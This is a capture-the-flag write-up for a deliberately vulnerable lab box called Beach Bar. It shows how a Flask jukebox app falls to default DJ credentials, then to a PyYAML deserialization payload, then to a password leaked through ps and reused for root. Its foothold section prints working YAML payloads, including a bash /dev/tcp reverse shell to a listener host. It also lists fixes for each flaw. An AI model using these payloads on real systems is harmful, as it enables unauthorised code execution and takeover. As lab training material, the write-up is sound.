---
difficulty: Easy
date: 2026-12-09
summary: Guessable DJ creds open a YAML import that deserializes to RCE; a root service leaks its password on the command line and it's reused for root.
tags: [web, flask, yaml, deserialization, rce, password-reuse, privesc]
---

# Beach Bar

Day 5 of Hacker Holidays — back at the Byte Lotus. The beach-bar "jukebox" is a Flask app that takes song requests from any guest with a phone, and the brief drops three hints up front: a DJ who never logs out, a song queue that "accepts a little more than song titles", and a service down the boardwalk quietly announcing *something*. The build shipped on a deadline with the trimmings still attached. Boot2Root: grab the user and root flags.

## Recon

Full port sweep, then a version scan on what's open:

```
nmap -p- 10.114.136.4
nmap -p22,80 -sCV 10.114.136.4
```

| Port | Service | Version / notes |
|------|---------|-----------------|
| 22   | ssh  | OpenSSH 9.6p1 (Ubuntu) — ECDSA + ED25519 host keys |
| 80   | http | gunicorn (Python WSGI) |

Only two ports, and SSH with no creds is a dead end for now, so the box is the web app. `curl -i` confirms the app bounces everything to a login page:

```
curl -i -s 10.114.136.4 | head
# HTTP/1.1 302 FOUND  →  Location: /login   (title "Beach Bar // Sign in")
```

`gobuster` with directory-list-2.3-medium just returns the same redirect for everything — nothing to enumerate while logged out. The way in is the login itself.

## Foothold — weak creds → YAML deserialization RCE

Fired up Burp to look at the login request for a brute-force angle, then tried the obvious themed guess first: **`dj:dj`**. It worked — straight into the DJ dashboard (the "DJ who never logs out").

The dashboard has `/export` and `/import`. `/export` downloads the playlist as a `.yml`; `/import` loads one back in. A Flask app round-tripping YAML is a classic **unsafe `yaml.load`** — it will deserialize arbitrary Python objects. Verified with a minimal payload that runs a command and returns its output in the loaded-playlist response:

```yaml
!!python/object/apply:subprocess.check_output
args:
  - ["whoami"]
```

Loading that returned `b'bartender\n'` — code execution as **bartender**. 

One gotcha: a single reverse-shell command string wouldn't fire. `subprocess.check_output` wants the command as a **list of separate arguments**, so the shell has to be split out explicitly:

```yaml
!!python/object/apply:subprocess.check_output
args:
  - ["/bin/bash", "-c", "bash -i >& /dev/tcp/10.114.76.104/4444 0>&1"]
```

Caught it on a listener:

```
nc -nlvp 4444
# Connection received from 10.114.136.4
bartender@tryhackme-2404:/opt/beach-bar/webapp$
```

The app lives in `/opt/beach-bar/webapp` (`app.py`, `templates/`, `requirements.txt`).

> **Finding #1 — guessable/demo credentials.** `dj:dj` is trivially guessable and clearly a leftover demo login. Fix: remove demo accounts before shipping; enforce a real password policy.
>
> **Finding #2 — YAML deserialization RCE.** The import uses an unsafe loader on attacker-controlled YAML. Fix: parse with `yaml.safe_load` (and validate the schema), never the full loader on untrusted input.

User flag:

```
cat /home/bartender/user.txt
THM{redacted}
```

## Privilege escalation — password on the command line → credential reuse

The briefing's "service down the boardwalk" hint points at a second process. `ps auxww` shows it:

```
root  613  /opt/beach-bar/venv/bin/python /opt/beach-bar/jukeboxd/jukeboxd.py \
           --stream-pass <REDACTED> --bitrate 320k
root  614  gunicorn -w 2 -b 0.0.0.0:80 --user bartender --group bartender app:app
```

The `jukeboxd` streaming daemon runs as **root** and takes its stream password as a `--stream-pass` command-line argument — so it sits in the process table in plain sight, readable by any user including bartender. (The gunicorn master is root too, but it drops its workers to bartender.)

`su` needs a real TTY, so I stabilised the shell first:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm-256color
# Ctrl-Z  →  stty raw -echo; fg
```

Then the leaked stream password was simply **reused** as root's password:

```bash
su root        # password = jukeboxd --stream-pass value (redacted)
cat /root/root.txt
```

Root flag:

```
THM{redacted}
```

> **Finding #3 — secret on the command line + password reuse.** A root service exposes its password via `ps`, and that password doubles as root's login. Fix: never pass secrets as CLI args (use an env-file, a config with tight perms, or a secrets manager), and use unique credentials per account/service.

## The full path, in one line

`dj:dj` login → `/import` deserializes attacker YAML (`!!python/object/apply:subprocess.check_output`) → reverse shell as `bartender` → user flag → `ps auxww` leaks root `jukeboxd --stream-pass` → `su root` with the reused password → root.

## Remediation

- **Drop demo/default accounts** (`dj:dj`) and require strong, unique passwords.
- **Parse untrusted YAML with `yaml.safe_load`** — the full loader turning `!!python/object/apply` into live calls is the whole bug. Validate the playlist against an expected schema.
- **Keep secrets off the command line.** Anything in `argv` is world-readable via `/proc`; use an environment file or secrets manager with restricted permissions.
- **No password reuse across a service and an interactive login** — the stream password should never also be root's password.
- Run the web stack and the streamer under **least privilege**; neither needs to be launched as root.
